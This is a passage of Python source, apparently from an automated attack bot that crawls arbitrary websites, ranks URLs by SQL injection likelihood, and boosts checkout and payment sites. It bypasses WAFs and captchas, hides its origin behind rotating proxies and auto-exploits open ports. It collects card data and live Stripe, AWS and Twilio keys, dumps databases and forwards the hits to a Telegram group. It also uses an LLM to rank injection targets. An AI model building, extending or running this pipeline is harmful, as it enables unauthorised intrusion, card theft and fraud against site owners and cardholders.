            # These extensions are primary SQLi targets; crawl will discover params
            _injectable_exts = ('.php', '.asp', '.aspx', '.jsp', '.cfm', '.cgi', '.pl')
            path_lower = parsed.path.lower()
            for ext in _injectable_exts:
                if path_lower.endswith(ext) or (ext + '/') in path_lower or (ext + '?') in path_lower:
                    return True

            # ── ACCEPT: REST-style numeric path segments (/product/123) ──
            # v6.0: These are often rewritten param URLs → likely injectable
            import re as _re
            if _re.search(r'/\d{1,8}(?:/|$)', parsed.path):
                return True

            # No store signals found → skip
            return False
        except Exception:
            return True  # On error, allow through

    def _content_hash(self, content: str) -> str:
        """Generate hash for content deduplication."""
        # Strip whitespace-only differences
        cleaned = re.sub(r"\s+", " ", content[:5000]).strip() if content else ""
        return hashlib.md5(cleaned.encode(errors="ignore")).hexdigest()

    def _is_duplicate_content(self, content: str, url: str) -> bool:
        """Check if content is a duplicate (same page served at different URL)."""
        h = self._content_hash(content)
        if h in self._content_hashes:
            return True
        try:
            if self.db.is_content_seen(content[:5000]):
                self._content_hashes.add(h)
                return True
        except DatabaseError:
            pass  # Fall back to in-memory only
        # M5: prune if over limit (keep recent half)
        if len(self._content_hashes) >= self._CONTENT_HASH_MAX:
            keep = list(self._content_hashes)[self._CONTENT_HASH_MAX // 2:]
            self._content_hashes = set(keep)
        self._content_hashes.add(h)
        try:
            self.db.add_content_hash(content[:5000], url)
        except DatabaseError:
            pass  # In-memory hash already added
        return False

    async def _detect_soft_404(self, domain: str, session) -> Optional[str]:
        """Fetch a known-nonexistent page to fingerprint the soft-404 response."""
        if domain in self._soft404_cache:
            return self._soft404_cache[domain]

        try:
            fake_path = f"/{''.join(random.choices('abcdefghijklmnop', k=12))}.php"
            test_url = f"https://{domain}{fake_path}"

            async with session.get(test_url, allow_redirects=True, ssl=False) as resp:
                body = await resp.text(errors="ignore")
                fingerprint = self._content_hash(body)
                # M6: prune soft404 cache if over limit
                if len(self._soft404_cache) >= self._SOFT404_MAX:
                    # Evict oldest half
                    keys = list(self._soft404_cache.keys())
                    for k in keys[:len(keys)//2]:
                        del self._soft404_cache[k]
                self._soft404_cache[domain] = fingerprint
                self.db.set_soft404_fingerprint(domain, fingerprint)
                return fingerprint
        except Exception:
            return None

    def _is_soft_404(self, content: str, domain: str) -> bool:
        """Check if the content matches the soft-404 fingerprint for this domain."""
        if not self.config.soft404_detection:
            return False
        try:
            fingerprint = self._soft404_cache.get(
                domain
            ) or self.db.get_soft404_fingerprint(domain)
        except DatabaseError:
            fingerprint = self._soft404_cache.get(domain)
        if not fingerprint:
            return False
        content_hash = self._content_hash(content)
        return content_hash == fingerprint

    def _track_error(self, category: str, msg: str, url: Optional[str] = None):
        """Track an error by category for cycle/lifetime summaries.

        Categories: search, precheck, waf, sqli, dump, export, db, network, timeout, unknown
        """
        self._error_counts[category] = self._error_counts.get(category, 0) + 1
        self._cycle_errors += 1
        self._total_errors += 1
        self._last_error_time = datetime.now().isoformat()
        sample = f"{msg[:120]}"
        if url:
            sample = f"{url[:60]} → {msg[:100]}"
        self._error_samples[category] = sample
        logger.warning(f"[ERR:{category}] {sample}")

    async def _report_dedup(self, url: str, finding_type: str, finding_key: str, message: str):
        """Report a finding only if it hasn't been reported before (dedup)."""
        from urllib.parse import urlparse
        domain = urlparse(url).netloc or url
        try:
            if self.db.record_finding(domain, finding_type, finding_key, source_url=url):
                await self.reporter.report_finding(url, message)
            else:
                logger.debug(f"Dedup skip: {finding_type}:{finding_key} on {domain} (also found on {url})")
        except DatabaseError as e:
            # DB dedup failed — report anyway to avoid losing findings
            logger.warning(f"DB dedup error, reporting anyway: {e}")
            await self.reporter.report_finding(url, message)

    def _reset_cycle_errors(self):
        """Reset per-cycle error counters (called at cycle start)."""
        self._cycle_errors = 0
        self._error_counts.clear()
        self._error_samples.clear()

    def _get_error_summary(self) -> str:
        """Build a compact error summary string for cycle reports."""
        if not self._error_counts:
            return ""
        parts = []
        for cat in sorted(self._error_counts, key=lambda k: self._error_counts.get(k, 0), reverse=True):
            cnt = self._error_counts[cat]
            sample = self._error_samples.get(cat, "")
            parts.append(f"  {cat}: {cnt}x — {sample[:80]}")
        header = f"⚠️ <b>{self._cycle_errors} errors this cycle</b> ({self._total_errors} lifetime)"
        return header + "\n" + "\n".join(parts[:8])  # Top 8 categories

    def _score_url_priority(self, url: str, waf_info=None) -> int:
        """Score URL for priority queue — higher = process first."""
        score = 50  # Base score
        parsed = urlparse(url)

        # Has parameters → higher priority
        if parsed.query:
            params = parsed.query.split("&")
            score += len(params) * 5

            # Track param quality
            _TRACKING_PARAMS = {
                "utm_source", "utm_medium", "utm_campaign", "utm_term",
                "utm_content", "fbclid", "gclid", "gclsrc", "msclkid",
                "dclid", "mc_cid", "mc_eid", "ref", "referer",
            }
            has_real_param = False

            for p in params:
                parts = p.split("=", 1)
                name = parts[0].lower()
                value = parts[1] if len(parts) > 1 else ""

                # High-value ID params (classic SQLi targets)
                if name in (
                    "id", "pid", "uid", "cid", "product_id",
                    "item_id", "cat", "category", "article_id",
                    "news_id", "page_id", "user_id", "order_id",
                    "invoice_id", "record", "row", "num",
                ):
                    score += 15
                    has_real_param = True
                    # Numeric value = even more likely injectable
                    if value.isdigit():
                        score += 10
                # Sort/order/limit params (ORDER BY / LIMIT injection)
                elif name in (
                    "sort", "order", "orderby", "sortby", "limit",
                    "offset", "dir", "direction", "asc", "desc",
                    "sortfield", "column", "col", "field", "group",
                ):
                    score += 12
                    has_real_param = True
                # Search/query params (LIKE injection, UNION)
                elif name in ("search", "q", "query", "keyword", "s", "term"):
                    score += 10
                    has_real_param = True
                # Filter/where params (direct SQL influence)
                elif name in (
                    "filter", "where", "having", "status", "type",
                    "action", "view", "table", "name", "email",
                    "username", "login", "password", "pass",
                ):
                    score += 8
                    has_real_param = True
                # File/path params (possible LFI/SQLi crossover)
                elif name in ("file", "path", "page", "include", "url", "src", "dest"):
                    score += 6
                    has_real_param = True
                elif name not in _TRACKING_PARAMS:
                    has_real_param = True

            # If ALL params are tracking-only, heavy penalty
            if not has_real_param:
                score -= 30

        else:
            # No parameters at all → very low priority for SQLi
            score -= 20

        # WAF risk affects priority
        if waf_info:
            risk = waf_info.risk_level if hasattr(waf_info, "risk_level") else "unknown"
            if risk == "low":
                score += 20
            elif risk == "medium":
                score += 10
            elif risk == "high":
                score -= 10
            elif risk == "extreme":
                score -= 30

            # Known CMS → know the DBMS → faster testing
            if hasattr(waf_info, "cms") and waf_info.cms:
                score += 10

        # File extension hints
        path = parsed.path.lower()
        if path.endswith(".php"):
            score += 10
        elif path.endswith((".asp", ".aspx")):
            score += 8
        elif path.endswith(".jsp"):
            score += 8
        elif path.endswith(".cfm"):
            score += 7
        # Dynamic path patterns (e.g., /product/123, /api/v1/users/5)
        path_parts = path.rstrip("/").split("/")
        for part in path_parts:
            if part.isdigit():
                score += 8  # Numeric path segment = likely DB-backed
                break

        # ★ Payment-confirmed domain → massive priority boost
        if hasattr(self, '_payment_domains') and self._payment_domains:
            domain = parsed.netloc.lower()
            if domain in self._payment_domains:
                score += 100  # Confirmed payment site goes first

        # v8.4: Card-related URL path segments get priority boost
        _card_path_keywords = (
            'checkout', 'payment', 'billing', 'cart', 'order',
            'invoice', 'purchase', 'transaction', 'card', 'pay',
            'store', 'shop', 'product', 'catalog',
        )
        _path_lower = path.lower()
        for kw in _card_path_keywords:
            if kw in _path_lower:
                score += 15
                break

        return score

    # ══════════════════════════════════════════════════════════
    #  v9.6: LLM URL RE-SCORING
    # ══════════════════════════════════════════════════════════

    async def _llm_rescore_urls(self, urls: list) -> list:
        """Re-rank URLs in the ambiguous mid-range using LLM scoring.

        Takes an already-sorted URL list, picks URLs whose heuristic score
        is in the ambiguous zone (30-70), asks the LLM to rate them 1-10
        for SQL injection potential, and re-sorts based on combined score.

        Returns re-sorted URL list.  Fail-open: returns original on error.
        """
        try:
            import llm_client
        except ImportError:
            return urls

        if len(urls) < 5 or not await llm_client.is_available():
            return urls

        # Find ambiguous URLs (heuristic score 30-70)
        scored = [(u, self._score_url_priority(u)) for u in urls]
        ambiguous = [(u, s) for u, s in scored if 30 <= s <= 70]

        if not ambiguous or len(ambiguous) < 3:
            return urls

        # Sample up to 20 ambiguous URLs
        sample = ambiguous[:20]

        _SYS = (
            "You are a penetration testing URL analyst. Rate URLs for SQL injection "
            "potential. Consider parameter names, path structure, and file extensions."
        )
        lines = []
        for i, (u, _) in enumerate(sample):
            lines.append(f"[{i}] {u[:150]}")

        prompt = (
            "Rate each URL from 1 (unlikely injectable) to 10 (very likely injectable).\n"
            "Reply with ONLY the index and rating, one per line.\n"
            "Example:\n[0] 8\n[1] 3\n\n"
            "URLs:\n" + "\n".join(lines)
        )

        raw = await llm_client.ask(prompt, system=_SYS, temperature=0.1, max_tokens=256)
        if not raw:
            return urls

        # Parse LLM scores
        import re as _re
        llm_scores: dict[str, int] = {}
        for line in raw.strip().splitlines():
            m = _re.match(r'\[(\d+)\]\s*(\d+)', line.strip())
            if m:
                idx = int(m.group(1))
                rating = min(10, max(1, int(m.group(2))))
                if idx < len(sample):
                    llm_scores[sample[idx][0]] = rating

        if not llm_scores:
            return urls

        # Combine: heuristic score + (LLM rating * 5) for rescored URLs
        combined = {}
        for u, s in scored:
            if u in llm_scores:
                combined[u] = s + (llm_scores[u] * 5)
            else:
                combined[u] = s

        urls_resorted = sorted(urls, key=lambda u: combined.get(u, 0), reverse=True)
        logger.info(f"[LLM] Re-scored {len(llm_scores)}/{len(urls)} URLs")
        return urls_resorted

    def set_telegram_context(self, bot, chat_id: int, report_group_id: int = None):
        """Store telegram bot and chat for progress messages.
        
        Args:
            bot: Telegram bot instance
            chat_id: Primary chat ID for progress messages
            report_group_id: Group ID for critical findings (auto-reporting)
        """
        self._bot = bot
        self._chat_id = chat_id
        self._report_chat_id = report_group_id or chat_id

    def set_report_group(self, chat_id: int):
        """Set a group/channel to receive all findings."""
        self._report_chat_id = chat_id
        logger.info(f"Report group set: {chat_id}")

    async def _send_to_report_group(self, text: str):
        """Forward a finding to the dedicated report group."""
        if self._bot and self._report_chat_id:
            try:
                await asyncio.wait_for(
                    self._bot.send_message(
                        chat_id=self._report_chat_id,
                        text=text,
                        parse_mode="HTML",
                    ),
                    timeout=15.0,  # v10h.2: hard cap on report group send
                )
            except asyncio.TimeoutError:
                logger.debug("Report group send timed out (>15s) — dropped")
            except Exception as e:
                logger.debug(f"Report group send failed: {e}")

    async def _send_progress(self, text: str):
        """Send a progress update to the user's chat.

        Rate-limited to 1 message per 2 seconds to avoid Telegram flood-control
        errors that occur when rapid back-to-back cycle-start messages fire.
        Retries once on timeout before dropping.
        """
        # Enforce ≥2s between sends (Telegram flood control)
        _now = asyncio.get_event_loop().time()
        _gap = _now - getattr(self, '_last_tg_send', 0.0)
        if _gap < 2.0:
            await asyncio.sleep(2.0 - _gap)
        self._last_tg_send = asyncio.get_event_loop().time()

        if self._bot and self._chat_id:
            for _attempt in range(2):  # retry once on timeout
                try:
                    await asyncio.wait_for(
                        self._bot.send_message(
                            chat_id=self._chat_id,
                            text=text,
                            parse_mode="HTML",
                        ),
                        timeout=30.0,  # v11: bumped 15→30s, retry once
                    )
                    return  # success
                except asyncio.TimeoutError:
                    if _attempt == 0:
                        logger.warning("Progress send timed out (>30s) — retrying…")
                        await asyncio.sleep(3)
                    else:
                        logger.warning("Progress send timed out on retry — dropped")
                except Exception as e:
                    logger.error(f"Progress send failed: {e}")
                    return  # non-timeout errors: don't retry
        # Also forward findings (HIT / vuln / secret / dump) to report group
        if self._report_chat_id and self._report_chat_id != self._chat_id:
            keywords = (
                "HIT",
                "SQLi",
                "vuln",
                "secret",
                "dump",
                "card",
                "gateway",
                "B3",
                "injectable",
                "CRITICAL",
                "FlareSolverr got",
                "GCP",
                "Twilio",
                "AWS",
                "Stripe",
                "API Key",
            )
            if any(kw.lower() in text.lower() for kw in keywords):
                await self._send_to_report_group(text)

    async def _get_shared_session(self):
        """Get or create the shared HTTP session with high-concurrency connection pool.
        
        v7.0 E.2: Tuned pool — higher per-host limit, keepalive, force_close=False.
        v7.0 E.3: Uses aiodns AsyncResolver when available for non-blocking DNS.
        C1 fix: Double-check locking to prevent duplicate session creation.
        """
        if self._shared_session is not None and not self._shared_session.closed:
            return self._shared_session
        async with self._session_lock:
            # Double-check after acquiring lock
            if self._shared_session is not None and not self._shared_session.closed:
                return self._shared_session
            import aiohttp as _aio

            # v7.0 E.3: Async DNS — use aiodns if installed for non-blocking resolution
            _resolver = None
            try:
                from aiohttp.resolver import AsyncResolver
                _resolver = AsyncResolver()
                logger.debug("[E.3] Using aiodns AsyncResolver for non-blocking DNS")
            except (ImportError, Exception):
                pass  # Fall back to default threaded resolver

            self._shared_session = _aio.ClientSession(
                timeout=_aio.ClientTimeout(total=30, connect=10, sock_connect=10, sock_read=20),  # v15: 60s→30s total, added per-stage timeouts
                connector=_aio.TCPConnector(
                    ssl=False,
                    limit=2000,           # v10h.2: cap at 2000 (was 0/unlimited) prevents FD exhaustion
                    limit_per_host=20,    # v7.0 E.2: 20 per host (was 10)
                    ttl_dns_cache=600,    # v7.0 E.2: 10min DNS cache (was 5min)
                    enable_cleanup_closed=True,
                    force_close=False,    # v7.0 E.2: Reuse connections (keep-alive)
                    keepalive_timeout=15, # v10h.2: 15s idle (was 30) — flush stale sockets faster
                    resolver=_resolver,   # v7.0 E.3
                ),
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                    "Connection": "keep-alive",  # v7.0 E.2: Explicit keep-alive
                },
            )
        return self._shared_session

    async def process_url(self, url: str) -> Dict:
        """Process a single URL through the full pipeline.

        Steps:
        1. Soft-404 detection
        2. Content deduplication
        3. WAF Detection
        4. Cookie extraction (b3, session, auth)
        5. Secret Extraction
        6. SQLi Testing (URL params + cookies + headers + POST)
        7. Data Dumping (if injectable)
        8. Report findings

        Returns:
            Dict with all findings
        """
        # CRITICAL FIX #2: Validate URL format and safety before processing
        if not validate_url(url):
            logger.warning(f"⚠ URL validation failed: {url[:100]}")
            return {
                "url": url,
                "timestamp": datetime.now().isoformat(),
                "error": "URL validation failed - contains unsafe characters or invalid format",
                "skipped": True,
            }
        
        result = {
            "url": url,
            "timestamp": datetime.now().isoformat(),
            "waf": None,
            "secrets": [],
            "sqli": [],
            "dumps": [],
            "cookies": {},
            "ports": [],
            "oob": [],
            "key_validations": [],
            "xss": [],
            "ssti": [],
            "nosql": [],
            "lfi": [],
            "ssrf": [],
            "cors": [],
            "redirects": [],
            "crlf": [],
            "js_analysis": None,
            "api_bruteforce": None,
            "subdomains": [],
            "dir_fuzz": [],
            "vulns": [],
            "mady_fed": 0,
        }

        domain = urlparse(url).netloc
        # NOTE: Domain/URL marking (add_seen_domain, add_processed_url) is
        # deferred to the END of process_url() so that failed or timed-out
        # URLs remain eligible for retry on the next cycle.
        self.urls_scanned += 1
        self.reporter.stats.urls_scanned += 1
        _processing_succeeded = False  # Set True only when pipeline completes
        
        # v15: Track URL processing time for slowdown detection
        import time as _time_tracking
        _url_start_time = _time_tracking.monotonic()

        import aiohttp

        try:
            session = await self._get_shared_session()

            # Get a rotating proxy for this URL's pipeline
            # This ensures WAF/SQLi/cookie requests don't expose the server IP
            _url_proxy = None
            if self.proxy_manager and self.proxy_manager.has_proxies:
                try:
                    _pi = await self.proxy_manager.get_proxy(domain)
                    if _pi:
                        _url_proxy = _pi.url
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass

            # v10g: Quick-reject known zero-value domains (major CDN media/news sites
            # with no injectable payment endpoints) — skip before consuming a semaphore slot.
            _QUICK_REJECT_SUFFIXES = (
                "amazon.com", "amazon.co.uk", "amazon.de", "amazon.fr", "amazon.ca",
                "amazon.com.mx", "amazon.com.au", "amazon.in", "amazon.co.jp",
                "ebay.com", "facebook.com", "instagram.com", "twitter.com", "x.com",
                "youtube.com", "reddit.com", "wikipedia.org", "google.com",
                "weforum.org", "cbssports.com", "foxsports.com", "espn.com",
                "drudgereport.com", "nypost.com", "denverpost.com", "dailycaller.com",
                "abcnews.com", "cnn.com", "foxnews.com", "nbcnews.com",
                "theverge.com", "wired.com", "techcrunch.com", "engadget.com",
                "dafont.com", "foodnetwork.com", "time.com", "fortune.com",
                "wsj.com", "ft.com", "bloomberg.com", "businessinsider.com",
                "pornv.xxx", "sexm.xxx", "porndig.com", "homemoviestube.com",
                "yardbarker.com", "hawkeyesports.com", "hawkcentral.com",
                "desmoinesregister.com", "247mahjong.com", "computerhope.com",
                "techterms.com", "thurrott.com", "dezeen.com", "theringer.com",
                "hellomagazine.com", "futuremarketinsights.com",
                "proceso.com.mx", "radioformula.com.mx", "heraldodemexico.com.mx",
                "la-lista.com", "enfoquenoticias.com.mx", "gob.mx",
            )
            _domain_bare = domain.removeprefix("www.").split(":")[0]
            if any(_domain_bare == d or _domain_bare.endswith("." + d) for d in _QUICK_REJECT_SUFFIXES):
                logger.debug(f"[QuickReject] Skipping known low-value domain: {domain}")
                _processing_succeeded = True
                return result

            # v10g: Per-domain 30-min timeout cooldown — if a domain timed out
            # recently, skip without burning a semaphore slot or the 90s clock.
            import time as _time_pre
            _cooldown_until = self._domain_timeout_cooldown.get(domain, 0)
            if _time_pre.monotonic() < _cooldown_until:
                _cd_left = int(_cooldown_until - _time_pre.monotonic())
                logger.debug(f"[DomainCooldown] Skipping {domain} — cooldown {_cd_left}s remaining")
                _processing_succeeded = True
                return result

            async with self._url_semaphore:
                    # v8.4: Track recon elapsed time — skip non-essential stages
                    # when budget exceeded so SQLi+dump always get their full time.
                    import time as _time_mod
                    _recon_start = _time_mod.monotonic()
                    _recon_budget = getattr(self.config, 'recon_time_budget', 30.0)

                    def _recon_budget_exceeded():
                        return (_time_mod.monotonic() - _recon_start) > _recon_budget

                    # Step 0: Soft-404 detection
                    if self.config.soft404_detection:
                        try:
                            await self._detect_soft_404(domain, session)
                        except Exception as e:
                            logger.debug(f"Soft-404 detection failed for {domain}: {e}")

                    # v4.2.1 speed mode: skip heavy recon stages when URL already
                    # has query params (from dork results) — go straight to
                    # cookies → crawl → SQLi → dump, which is the card-finding path.
                    _has_query_params = bool(urlparse(url).query)

                    # ── v7.0 E.4: Pre-fetch & cache the initial response ──────
                    # This single fetch is reused by WAF detection, cookie extraction,
                    # secret extraction, and JS analysis — saving 2-4 redundant requests.
                    _cached = self._response_cache.get(url)
                    if _cached is None:
                        try:
                            async with session.get(
                                url, ssl=False, allow_redirects=True,
                                proxy=_url_proxy,
                                timeout=aiohttp.ClientTimeout(total=self.config.stage_timeout_waf),
                            ) as _init_resp:
                                _init_body = await _init_resp.text(errors="ignore")
                                _init_headers = dict(_init_resp.headers)
                                _init_status = _init_resp.status
                                self._response_cache.put(url, _init_status, _init_headers, _init_body)
                                _cached = self._response_cache.get(url)
                        except (aiohttp.ClientError, asyncio.TimeoutError, OSError) as e:
                            logger.debug(f"Pre-fetch failed for {url}: {e} — skipping")
                            _processing_succeeded = True
                            return result

                    # Step 1: WAF Detection
                    # v11: Domain-level WAF cache — skip re-detection for same domain
                    waf_info = None
                    waf_name = None
                    _url_domain = urlparse(url).hostname or ""
                    _cached_intel = self._domain_intel_cache.get(_url_domain)
                    if _cached_intel and _cached_intel.get("waf_checked"):
                        waf_info = _cached_intel.get("waf_info")
                        waf_name = _cached_intel.get("waf_name")
                        if waf_info:
                            result["waf"] = {
                                "name": waf_info.waf,
                                "cdn": waf_info.cdn,
                                "bot_protection": waf_info.bot_protection,
                                "risk": waf_info.risk_level,
                                "cms": getattr(waf_info, "cms", None),
                            }
                        logger.debug(f"[WAF] Using cached intel for {_url_domain}: waf={waf_name}")
                    elif self.config.waf_detection_enabled:
                        try:
                            waf_info = await asyncio.wait_for(
                                self.waf_detector.detect(
                                    url, session, proxy=_url_proxy,
                                    cached_body=_cached.body if _cached else None,
                                    cached_headers=_cached.headers if _cached else None,
                                    cached_status=_cached.status if _cached else None,
                                ),
                                timeout=self.config.stage_timeout_waf,
                            )
                            waf_name = waf_info.waf
                            result["waf"] = {
                                "name": waf_info.waf,
                                "cdn": waf_info.cdn,
                                "bot_protection": waf_info.bot_protection,
                                "risk": waf_info.risk_level,
                                "cms": waf_info.cms,
                            }
                            
                            # v11: Cache domain-level WAF intel
                            if _url_domain:
                                self._domain_intel_cache.setdefault(_url_domain, {}).update({
                                    "waf_checked": True,
                                    "waf_info": waf_info,
                                    "waf_name": waf_name,
                                })

                            # Skip if too protected (unless captcha can be solved)
                            should_skip = False
                            if (
                                self.config.waf_skip_extreme
                                and waf_info.risk_level == "extreme"
                            ):
                                should_skip = True
                            if (
                                self.config.waf_skip_high
                                and waf_info.risk_level == "high"
                            ):
                                should_skip = True

                            # Attempt captcha solving if bot protection detected
                            if (
                                waf_info.bot_protection
                                and self.captcha_solver
                                and self.captcha_solver.auto_solve_target
                            ):
                                from captcha_solver import SitekeyExtractor

                                captcha_type = SitekeyExtractor.detect_type_from_name(
                                    waf_info.bot_protection
                                )
                                if captcha_type:
                                    logger.info(
                                        f"Bot protection ({waf_info.bot_protection}) on {url} — attempting captcha solve"
                                    )
                                    # Fetch page HTML for sitekey extraction
                                    try:
                                        async with session.get(
                                            url, ssl=False
                                        ) as captcha_resp:
                                            captcha_html = await captcha_resp.text()
                                        solve_result = (
                                            await self.captcha_solver.solve_from_html(
                                                captcha_html, url
                                            )
                                        )
                                        if solve_result.success:
                                            logger.info(
                                                f"Captcha solved for {url} via {solve_result.provider} — proceeding"
                                            )
                                            should_skip = False  # Override skip, we solved the captcha
                                    except Exception as e:
                                        logger.debug(
                                            f"Captcha solve attempt failed for {url}: {e}"
                                        )

                            if should_skip:
                                # v9.11: Auto-wire ratelimit bypass before giving up
                                if self.ratelimit_bypass and getattr(self.config, 'ratelimit_bypass_auto', True):
                                    try:
                                        logger.info(f"[WAF] Attempting ratelimit bypass for {url[:60]}...")
                                        bypass_result = await asyncio.wait_for(
                                            self.ratelimit_bypass.bypass(url, session=session),
                                            timeout=30.0,
                                        )
                                        if bypass_result and getattr(bypass_result, 'success', False):
                                            logger.info(f"[WAF] Ratelimit bypass succeeded for {url[:60]} via {getattr(bypass_result, 'method', 'unknown')}")
                                            should_skip = False  # Override — bypass worked
                                            if self.reporter:
                                                try:
                                                    await self._report_dedup(
                                                        url, "waf_bypass", waf_name or "unknown",
                                                        f"🚀 <b>WAF Bypass Succeeded</b>\n"
                                                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                                        f"<b>WAF:</b> {waf_name or 'unknown'}\n"
                                                        f"<b>Method:</b> {getattr(bypass_result, 'method', 'unknown')}",
                                                    )
                                                except Exception:
                                                    pass
                                    except asyncio.TimeoutError:
                                        logger.debug(f"[WAF] Ratelimit bypass timed out for {url[:60]}")
                                    except Exception as e:
                                        logger.debug(f"[WAF] Ratelimit bypass error: {e}")

                            if should_skip:
                                logger.info(
                                    f"Skipping {url} — {waf_info.risk_level} protection ({waf_info.waf or waf_info.bot_protection})"
                                )
                                # v7.1: Record WAF skip for permanent auto-ban tracking
                                try:
                                    _skip_domain = urlparse(url).netloc.lower().split(":")[0]
                                    self.db.record_waf_skip(_skip_domain, waf_name or "")
                                    # v7.1: Trip circuit breaker with 24h block for WAF domains
                                    self.db.record_domain_failure(
                                        _skip_domain,
                                        block_seconds=86400,   # 24 hours
                                        failure_threshold=5,   # v9.4: Relaxed — was 2, real stores need retries
                                    )
                                    # Check if this domain should now be permanently banned
                                    if self.db.is_domain_waf_banned(_skip_domain):
                                        self._waf_banned_domains.add(_skip_domain)
                                        logger.info(f"WAF auto-ban: {_skip_domain} permanently banned (10+ WAF skips)")
                                except Exception as e:
                                    logger.debug(f"WAF ban tracking error: {e}")
                                # Mark WAF-blocked URLs as processed so they don't get retried —
                                # Cloudflare/Imperva/DataDome won't disappear between cycles
                                _processing_succeeded = True
                                return result
                        except asyncio.TimeoutError:
                            logger.debug(f"WAF detection timed out for {url} — site unreachable, skipping")
                            _processing_succeeded = True  # Don't retry unreachable sites
                            return result
                        except (aiohttp.ClientError, OSError) as e:
                            logger.debug(f"WAF detection connection error for {url}: {e} — skipping")
                            _processing_succeeded = True
                            return result
                        except Exception as e:
                            logger.debug(f"WAF detection failed for {url}: {e}")

                    # ── v7.0 E.5: Parallel recon batch ─────────────────────
                    # Port scan + subdomain enum are independent domain-level stages.
                    # Run them concurrently instead of sequentially.
                    async def _stage_port_scan():
                        """Step 1b: Port Scanning (v3.10) + Auto-Exploit"""
                        if not (self.port_scanner and not _has_query_params):
                            return
                        try:
                            port_result = await asyncio.wait_for(
                                self.port_scanner.scan_and_report(url),
                                timeout=self.config.stage_timeout_port_scan,
                            )
                            if port_result and port_result.open_ports:
                                result["ports"] = [
                                    {
                                        "port": p.port,
                                        "service": p.service,
                                        "banner": p.banner,
                                        "version": p.version,
                                        "risk": p.risk,
                                    }
                                    for p in port_result.open_ports
                                ]
                                # v9.10: Track port stats in reporter
                                self.reporter.stats.ports_found += len(port_result.open_ports)
                                _unique_services = {p.service for p in port_result.open_ports if p.service}
                                self.reporter.stats.port_services += len(_unique_services)
                                pe = getattr(port_result, "_exploit_report", None)
                                if pe:
                                    for er in pe.results:
                                        self.found_cards.extend(er.cards_found)
                                        # v9.1: Validate port-exploit gateway keys before storing
                                        for _pgk in er.gateway_keys:
                                            _pgk_val = _pgk.get("value", "") if isinstance(_pgk, dict) else str(_pgk)
                                            _pgk_type = _pgk.get("type", "port_exploit") if isinstance(_pgk, dict) else "port_exploit"
                                            _pe_is_live = None
                                            if self.key_validator and _pgk_val:
                                                _det = self.key_validator.detect_keys(_pgk_val)
                                                if _det:
                                                    try:
                                                        _kv_r = await self.key_validator.validate_and_report(
                                                            _det[0]["type"], _det[0]["value"], source_url=url,
                                                        )
                                                        _pe_is_live = _kv_r.is_live
                                                        if not _kv_r.is_live:
                                                            logger.info(f"🔴 Dead port-exploit key filtered: {_pgk_type} from {url[:50]}")
                                                    except Exception as _e:
                                                        logger.debug(f"Port-exploit key validation failed: {_e}")
                                            self.found_gateways.append(
                                                {**({"url": url, "type": _pgk_type, "value": _pgk_val,
                                                     "source": "port_exploit", "time": datetime.now().isoformat(),
                                                     "is_live": _pe_is_live})}
                                            )
                                    if pe.alt_http_ports:
                                        result["alt_http_ports"] = pe.alt_http_ports
                        except asyncio.TimeoutError:
                            logger.debug(f"Port scan timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Port scan failed: {e}")

                    async def _stage_subdomain_enum():
                        """Step 1c: Subdomain Enumeration (once per base domain)"""
                        if not (getattr(self.config, "subdomain_enum_enabled", True) and not _has_query_params):
                            return
                        try:
                            base_domain = domain
                            if not self.db.is_domain_on_cooldown(
                                f"_subenum_{base_domain}", 24
                            ):
                                sub_result = await asyncio.wait_for(
                                    enumerate_subdomains(
                                        base_domain, check_live=True, timeout=5.0
                                    ),
                                    timeout=self.config.stage_timeout_subenum,
                                )
                                if sub_result.live_subdomains:
                                    result["subdomains"] = {
                                        "found": sub_result.total_found,
                                        "live": sub_result.total_live,
                                        "sources": sub_result.sources,
                                    }
                                    for sub in sub_result.live_subdomains:
                                        sub_url = f"https://{sub}/"
                                        if not self.db.is_url_processed(sub_url):
                                            self.db.add_seen_domain(sub)

                                    logger.info(
                                        f"[SubEnum] {base_domain}: {sub_result.total_found} found, "
                                        f"{sub_result.total_live} live"
                                    )
                                    await self._report_dedup(
                                        url, "subenum", base_domain,
                                        f"🌐 <b>Subdomain Enumeration</b>\n"
                                        f"<code>{base_domain}</code>\n"
                                        f"Found: {sub_result.total_found} | Live: {sub_result.total_live}\n"
                                        f"Sources: {', '.join(f'{k}={v}' for k, v in sub_result.sources.items())}\n"
                                        + (
                                            "Live:\n"
                                            + "\n".join(
                                                f"  • <code>{s}</code>"
                                                for s in sub_result.live_subdomains[:15]
                                            )
                                            if sub_result.live_subdomains
                                            else ""
                                        ),
                                    )
                                self.db.add_seen_domain(f"_subenum_{base_domain}")
                        except asyncio.TimeoutError:
                            logger.debug(f"Subdomain enumeration timed out for {domain}")
                            try:
                                self.db.add_seen_domain(f"_subenum_{domain}")
                            except Exception as _exc:
                                logger.debug(f"Suppressed Exception: {_exc}")
                                pass
                        except Exception as e:
                            logger.debug(f"Subdomain enumeration failed: {e}")

                    async def _stage_nuclei_scan():
                        """Step 1d: Nuclei CVE Scan (once per base domain, v7.0)"""
                        if not (self.nuclei_runner and not _has_query_params):
                            return
                        try:
                            base_domain = domain
                            cooldown_key = f"_nuclei_{base_domain}"
                            if self.db.is_domain_on_cooldown(cooldown_key, 24):
                                return
                            # Gather tech stack tags from domain_intel if available
                            tech_tags = []
                            if result.get("domain_intel") and isinstance(result["domain_intel"], dict):
                                for tech in result["domain_intel"].get("technologies", []):
                                    tech_tags.extend(
                                        self.nuclei_runner.TECH_TO_TAGS.get(tech.lower(), [])
                                    )
                            nuclei_result = await asyncio.wait_for(
                                self.nuclei_runner.scan(
                                    target=base_domain,
                                    severity=["critical", "high"],
                                    tags=list(set(tech_tags)) if tech_tags else None,
                                ),
                                timeout=getattr(self.config, 'stage_timeout_nuclei', 120),
                            )
                            if nuclei_result and nuclei_result.findings:
                                result["nuclei"] = {
                                    "findings": len(nuclei_result.findings),
                                    "critical": nuclei_result.critical_count,
                                    "high": nuclei_result.high_count,
                                    "cves": [f.cve_id for f in nuclei_result.findings if f.cve_id],
                                    "details": [
                                        {
                                            "template": f.template_id,
                                            "severity": f.severity,
                                            "cve": f.cve_id,
                                            "url": f.matched_url,
                                        }
                                        for f in nuclei_result.findings[:20]
                                    ],
                                }
                                # Build Telegram message
                                cve_list = [f.cve_id for f in nuclei_result.findings if f.cve_id]
                                msg = (
